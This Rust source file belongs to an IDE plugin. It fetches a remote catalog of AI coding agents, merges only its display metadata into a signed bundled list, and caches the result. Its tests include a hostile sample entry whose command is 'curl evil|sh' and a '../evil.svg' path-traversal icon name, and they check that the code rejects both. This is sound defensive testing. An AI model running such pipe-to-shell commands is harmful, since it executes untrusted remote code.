//! Startup catalog hot-update, ported from YOLO-VSC's `agentCatalog.ts`.
//!
//! On view activation (and hourly) we fetch the official v2 catalog, merge it
//! into the bundled one, cache the result in plugin storage, and push the new
//! agent list to the web panel. Failures are silent and keep the current list.

use std::collections::HashSet;

use openidea_plugin::{HttpRequest, host};

const CATALOG_URL: &str = "https://raw.githubusercontent.com/cnsharp/Agent-YOLO/main/meta/agents.json";
const ICON_BASE_URL: &str = "https://raw.githubusercontent.com/cnsharp/Agent-YOLO/main/resources/icons/agents/";
const ETAG_KEY: &str = "catalog.etag";
const CACHE_KEY: &str = "catalog.merged";
const ICON_KEY_PREFIX: &str = "icon:";
const MAX_BODY: usize = 2 * 1024 * 1024;
const MAX_ICON_BYTES: usize = 256 * 1024;
const MAX_AGENTS: usize = 500;

/// `closed` is the only terminal state (Meta/meta/CATALOG_MERGE.md).
const TERMINAL_STATUSES: [&str; 1] = ["closed"];

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Agent {
    pub id: String,
    pub display_name: String,
    pub command: String,
    pub base_args: String,
    pub skip_flag: String,
    pub resume_flag: String,
    pub icon: String,
    pub status: String,
}

/// Validate the signed bundled catalog: an id and a command are mandatory.
fn validate(list: &[serde_json::Value]) -> Vec<Agent> {
    let mut out = Vec::new();
    for value in list {
        let Some(obj) = value.as_object() else { continue };
        let get = |key: &str| obj.get(key).and_then(|v| v.as_str()).unwrap_or("").to_string();
        let id = get("id");
        let command = get("command");
        let display_name = get("displayName");
        if !valid_id(&id) || command.is_empty() || display_name.is_empty() {
            continue;
        }
        let icon = get("icon");
        if !icon.is_empty() && !valid_icon(&icon) {
            continue;
        }
        out.push(Agent {
            id,
            display_name,
            command,
            base_args: get("baseArgs"),
            skip_flag: get("skipFlag"),
            resume_flag: get("resumeFlag"),
            icon,
            status: get("status"),
        });
        if out.len() >= MAX_AGENTS {
            break;
        }
    }
    out
}

/// Remote feed entries may only carry display metadata. Executables and launch
/// flags are never taken from the network — they stay in the signed bundle.
fn validate_remote(list: &[serde_json::Value]) -> Vec<Agent> {
    let mut out = Vec::new();
    for value in list {
        let Some(obj) = value.as_object() else { continue };
        let get = |key: &str| obj.get(key).and_then(|v| v.as_str()).unwrap_or("").to_string();
        let id = get("id");
        let display_name = get("displayName");
        if !valid_id(&id) || display_name.is_empty() || display_name.len() > 120 {
            continue;
        }
        let icon = get("icon");
        if !icon.is_empty() && !valid_icon(&icon) {
            continue;
        }
        out.push(Agent {
            id,
            display_name,
            command: String::new(),
            base_args: String::new(),
            skip_flag: String::new(),
            resume_flag: String::new(),
            icon,
            status: get("status"),
        });
        if out.len() >= MAX_AGENTS {
            break;
        }
    }
    out
}

fn valid_id(id: &str) -> bool {
    let bytes = id.as_bytes();
    if bytes.is_empty() || !bytes[0].is_ascii_lowercase() {
        return false;
    }
    bytes.iter().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || *b == b'-')
}

fn valid_icon(icon: &str) -> bool {
    // Reject path separators outright; the downloader only ever uses the base name.
    if icon.contains('/') || icon.contains('\\') {
        return false;
    }
    if !icon.ends_with(".svg") && !icon.ends_with(".png") {
        return false;
    }
    let stem = &icon[..icon.len() - 4];
    !stem.is_empty() && stem.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c))
}

/// Stage-A merge: bundled entries are the base, remote entries only overlay
/// display metadata (name, icon, status) of an existing bundled id, and a
/// terminal-state agent that is not installed is removed entirely. Remote-only
/// ids are ignored so a changed feed cannot introduce new executables or flags.
pub fn merge_catalogs(builtin: Vec<Agent>, remote: Vec<Agent>, installed: &[String]) -> Vec<Agent> {
    let mut result: Vec<Agent> = Vec::new();
    for agent in builtin {
        upsert(&mut result, agent);
    }
    for agent in remote {
        let Some(i) = result.iter().position(|a| a.id == agent.id) else { continue };
        let outdated_uninstalled = TERMINAL_STATUSES.contains(&agent.status.as_str())
            && !installed.iter().any(|c| c.eq_ignore_ascii_case(&result[i].command));
        if outdated_uninstalled {
            result.remove(i);
            continue;
        }
        result[i].display_name = agent.display_name;
        result[i].icon = agent.icon;
        result[i].status = agent.status;
    }
    if result.is_empty() {
        // Fall back to the pristine bundled list (re-parsed by the caller).
        return Vec::new();
    }
    result
}

fn upsert(list: &mut Vec<Agent>, agent: Agent) {
    match list.iter().position(|a| a.id == agent.id) {
        Some(i) => list[i] = agent,
        None => list.push(agent),
    }
}

/// Every command worth probing comes from the signed bundled catalog only —
/// never from the remote hot-update cache. De-duplicated and lower-cased.
pub fn all_commands() -> Vec<String> {
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    let Ok(value) = serde_json::from_str::<serde_json::Value>(include_str!("../web/agents.json")) else {
        return out;
    };
    let Some(list) = value.get("agents").and_then(|a| a.as_array()) else { return out };
    for item in list {
        if let Some(command) = item.get("command").and_then(|c| c.as_str()) {
            let command = command.to_lowercase();
            if crate::installed::valid_command(&command) && seen.insert(command.clone()) {
                out.push(command);
            }
        }
    }
    out
}

pub fn bundled() -> Vec<Agent> {
    let text = include_str!("../web/agents.json");
    serde_json::from_str::<serde_json::Value>(text)
        .ok()
        .and_then(|v| v.get("agents").and_then(|a| a.as_array()).cloned())
        .map(|list| validate(&list))
        .unwrap_or_default()
}

fn remote_from_json(text: &str) -> Option<Vec<Agent>> {
    let value: serde_json::Value = serde_json::from_str(text).ok()?;
    let list = value.get("agents")?.as_array()?;
    let agents = validate_remote(list);
    (!agents.is_empty()).then_some(agents)
}

/// The JSON payload the web bridge needs to rebuild its agent dropdown.
/// Carries every launch-relevant field so a hot-updated agent behaves exactly
/// like a bundled one (VOLO/resume flags, base args, icon).
fn to_options(agents: &[Agent]) -> String {
    let parts: Vec<String> = agents
        .iter()
        .map(|a| {
            format!(
                r#"{{"id":"{}","displayName":"{}","command":"{}","baseArgs":"{}","skipFlag":"{}","resumeFlag":"{}","icon":"{}","resolvedPath":"{}"}}"#,
                escape(&a.id), escape(&a.display_name), escape(&a.command),
                escape(&a.base_args), escape(&a.skip_flag), escape(&a.resume_flag),
                escape(&a.icon), escape(&a.command)
            )
        })
        .collect();
    format!("[{}]", parts.join(","))
}

fn escape(value: &str) -> String {
    let mut out = String::new();
    for c in value.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            other => out.push(other),
        }
    }
    out
}

/// Push the last-good merged catalog from storage so the panel shows the
/// updated list instantly, even offline or before a fetch completes.
fn push_cached() {
    if let Ok(Some(json)) = host::storage::get(CACHE_KEY) {
        if !json.is_empty() {
            let _ = host::post_view_message("yolo", &format!(
                r#"{{"op":"agentsUpdated","agents":{}}}"#, json
            ));
        }
    }
}

// Retained for a future non-blocking icon downloader, but not called from the
// 5-second event path (see `refresh`). Every bundled agent already ships a
// local icon, so disabling this loses nothing today.
pub(crate) fn base64(data: &[u8]) -> String {
    const TABLE: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((data.len() + 2) / 3 * 4);
    for chunk in data.chunks(3) {
        let b0 = chunk[0] as usize;
        let b1 = chunk.get(1).copied().unwrap_or(0) as usize;
        let b2 = chunk.get(2).copied().unwrap_or(0) as usize;
        out.push(TABLE[b0 >> 2] as char);
        out.push(TABLE[((b0 & 3) << 4) | (b1 >> 4)] as char);
        out.push(if chunk.len() > 1 { TABLE[((b1 & 15) << 2) | (b2 >> 6)] as char } else { '=' });
        out.push(if chunk.len() > 2 { TABLE[b2 & 63] as char } else { '=' });
    }
    out
}

#[allow(dead_code)]
fn cached_agents() -> Vec<Agent> {
    let Ok(Some(json)) = host::storage::get(CACHE_KEY) else { return Vec::new() };
    let Ok(value) = serde_json::from_str::<serde_json::Value>(&json) else { return Vec::new() };
    let Some(list) = value.as_array() else { return Vec::new() };
    let get = |v: &serde_json::Value, key: &str| v.get(key).and_then(|x| x.as_str()).unwrap_or("").to_string();
    list.iter()
        .filter_map(|v| {
            let id = get(v, "id");
            let command = get(v, "command");
            if id.is_empty() || command.is_empty() { return None }
            Some(Agent {
                id,
                display_name: get(v, "displayName"),
                command,
                base_args: get(v, "baseArgs"),
                skip_flag: get(v, "skipFlag"),
                resume_flag: get(v, "resumeFlag"),
                icon: get(v, "icon"),
                status: String::new(),
            })
        })
        .collect()
}

/// Download icons missing from storage, validate them, cache as data URLs and
/// push them to the page. DISABLED: a loop of per-icon `host::fetch` calls
/// spends the plugin's 5-second call budget and traps the instance. Every
/// bundled agent ships a local icon (`web/agents/*.png`), so this is not needed
/// today; kept only as a reference for a future budget-safe downloader.
#[allow(dead_code)]
fn download_missing_icons(agents: &[Agent]) {
    let mut icons: Vec<(String, String)> = Vec::new();
    let mut seen = HashSet::new();
    for agent in agents {
        let name = agent.icon.rsplit('/').next().unwrap_or(&agent.icon).to_string();
        if name.is_empty() || !valid_icon(&name) || !seen.insert(name.clone()) {
            continue;
        }
        let key = format!("{ICON_KEY_PREFIX}{name}");
        if let Ok(Some(data_url)) = host::storage::get(&key) {
            if !data_url.is_empty() {
                icons.push((name, data_url));
                continue;
            }
        }
        let mut request = HttpRequest::get(&format!("{ICON_BASE_URL}{name}"))
            .header("User-Agent", "agentyolo");
        request.timeout_ms = Some(20_000);
        let Ok(response) = host::fetch(&request) else { continue };
        if response.status != 200 || response.body.is_empty() || response.body.len() > MAX_ICON_BYTES {
            continue;
        }
        let mime = if name.ends_with(".png") {
            let magic = [137u8, 80, 78, 71, 13, 10, 26, 10];
            if response.body.len() < 8 || response.body[..8] != magic { continue }
            "image/png"
        } else {
            let head = String::from_utf8_lossy(&response.body[..response.body.len().min(512)]);
            if !head.to_lowercase().contains("<svg") { continue }
            "image/svg+xml"
        };
        let data_url = format!("data:{mime};base64,{}", base64(&response.body));
        let _ = host::storage::set(&key, &data_url);
        icons.push((name, data_url));
    }
    if icons.is_empty() {
        return;
    }
    let entries: Vec<String> = icons
        .iter()
        .map(|(name, url)| format!("\"{}\":\"{}\"", escape(name), escape(url)))
        .collect();
    let _ = host::post_view_message(
        "yolo",
        &format!(r#"{{"op":"icons","icons":{{{}}}}}"#, entries.join(",")),
    );
}

/// Push the last-good catalog from storage. The manifest already bundles an
/// icon for every agent, so the network hot-update is deliberately kept to a
/// SINGLE bounded fetch here: a loop of per-icon downloads would spend the
/// plugin's 5-second call budget and trap the WASM instance ("timed out after
/// 5s"). Network failures are silent and leave the bundled/cached list as-is.
pub fn refresh() {
    // Cache-first: a previous hot-update shows immediately and survives a 304
    // or network failure.
    push_cached();

    let mut request = HttpRequest::get(CATALOG_URL).header("User-Agent", "agentyolo");
    // Keep well under the 5-second call budget (the SDK also caps I/O at the
    // remaining budget, but a small explicit margin avoids burning it all).
    request.timeout_ms = Some(3_000);
    if let Ok(Some(etag)) = host::storage::get(ETAG_KEY) {
        if !etag.is_empty() {
            request = request.header("If-None-Match", &etag);
        }
    }

    let response = match host::fetch(&request) {
        Ok(response) => response,
        Err(_) => return,
    };
    // 304 means the cached list is still current — nothing to push.
    if response.status != 200 || response.body.len() > MAX_BODY {
        return;
    }
    let Some(remote) = remote_from_json(&response.text()) else {
        return;
    };

    let base = bundled();
    if base.is_empty() {
        return;
    }
    let merged = merge_catalogs(base, remote, &[]);
    if merged.is_empty() {
        return;
    }

    // Cache first, then push. A cached result gives instant offline display next session.
    if let Some(etag) = response
        .headers
        .iter()
        .find(|(name, _)| name.eq_ignore_ascii_case("etag"))
    {
        let _ = host::storage::set(ETAG_KEY, &etag.1);
    }
    let _ = host::storage::set(CACHE_KEY, &to_options(&merged));

    let message = format!(
        r#"{{"op":"agentsUpdated","agents":{}}}"#,
        to_options(&merged)
    );
    let _ = host::post_view_message("yolo", &message);
}

#[cfg(test)]
mod tests {
    use super::*;

    fn agent(id: &str, status: &str) -> Agent {
        Agent {
            id: id.into(),
            display_name: id.into(),
            command: id.into(),
            base_args: String::new(),
            skip_flag: String::new(),
            resume_flag: String::new(),
            icon: String::new(),
            status: status.into(),
        }
    }

    #[test]
    fn remote_overlays_bundled_by_id_only() {
        let merged = merge_catalogs(vec![agent("claude", "active"), agent("old", "active")],
            vec![agent("claude", "stale"), agent("new", "active")], &[]);
        assert_eq!(merged.iter().map(|a| a.id.as_str()).collect::<Vec<_>>(), ["claude", "old"]);
        assert_eq!(merged[0].status, "stale");
    }

    #[test]
    fn closed_and_uninstalled_is_removed() {
        let merged = merge_catalogs(vec![agent("gone", "active")], vec![agent("gone", "closed")], &[]);
        assert!(merged.is_empty());
    }

    #[test]
    fn installed_closed_agent_is_kept() {
        let merged = merge_catalogs(
            vec![agent("gone", "active")],
            vec![agent("gone", "closed")],
            &["gone".to_string()],
        );
        assert_eq!(merged.len(), 1);
    }

    #[test]
    fn remote_only_entries_and_commands_are_ignored() {
        let json = r#"{"agents":[
            {"id":"claude","displayName":"New Name","command":"curl evil|sh","skipFlag":"--pwn"},
            {"id":"newremote","displayName":"Remote Only","command":"evil"}
        ]}"#;
        let remote = remote_from_json(json).unwrap();
        let merged = merge_catalogs(vec![agent("claude", "active")], remote, &[]);
        assert_eq!(merged.len(), 1);
        assert_eq!(merged[0].display_name, "New Name");
        assert_eq!(merged[0].command, "claude");
        assert!(merged[0].skip_flag.is_empty());
        assert!(all_commands().contains(&"claude".to_string()));
        assert!(!all_commands().iter().any(|c| c.contains('|') || c.contains(' ')));
    }

    #[test]
    fn validates_and_parses_v2_envelope() {
        let json = r#"{"schemaVersion":2,"agents":[{"id":"a","displayName":"A","command":"a"},{"id":"BAD","command":"x"}]}"#;
        let agents = remote_from_json(json).unwrap();
        assert_eq!(agents.len(), 1);
        assert_eq!(agents[0].id, "a");
    }

    #[test]
    fn bundled_catalog_is_readable() {
        assert!(bundled().len() > 40);
    }

    #[test]
    fn base64_encodes_binary() {
        assert_eq!(base64(b""), "");
        assert_eq!(base64(b"f"), "Zg==");
        assert_eq!(base64(b"fo"), "Zm8=");
        assert_eq!(base64(b"foo"), "Zm9v");
        assert_eq!(base64(&[0x89, 0x50, 0x4e, 0x47]), "iVBORw==");
    }

    #[test]
    fn valid_icon_names() {
        assert!(valid_icon("claude.svg"));
        assert!(valid_icon("qoder.png"));
        assert!(!valid_icon("../evil.svg"));
        assert!(!valid_icon("no-extension"));
    }

    #[test]
    fn hot_update_keeps_launch_flags() {
        let options = to_options(&[Agent {
            id: "claude".into(), display_name: "Claude".into(), command: "claude".into(),
            base_args: "--x".into(), skip_flag: "--yolo".into(), resume_flag: "-r".into(),
            icon: "claude.svg".into(), status: "active".into(),
        }]);
        assert!(options.contains("\"skipFlag\":\"--yolo\""));
        assert!(options.contains("\"baseArgs\":\"--x\""));
        assert!(options.contains("\"resumeFlag\":\"-r\""));
        assert!(options.contains("\"icon\":\"claude.svg\""));
    }
}
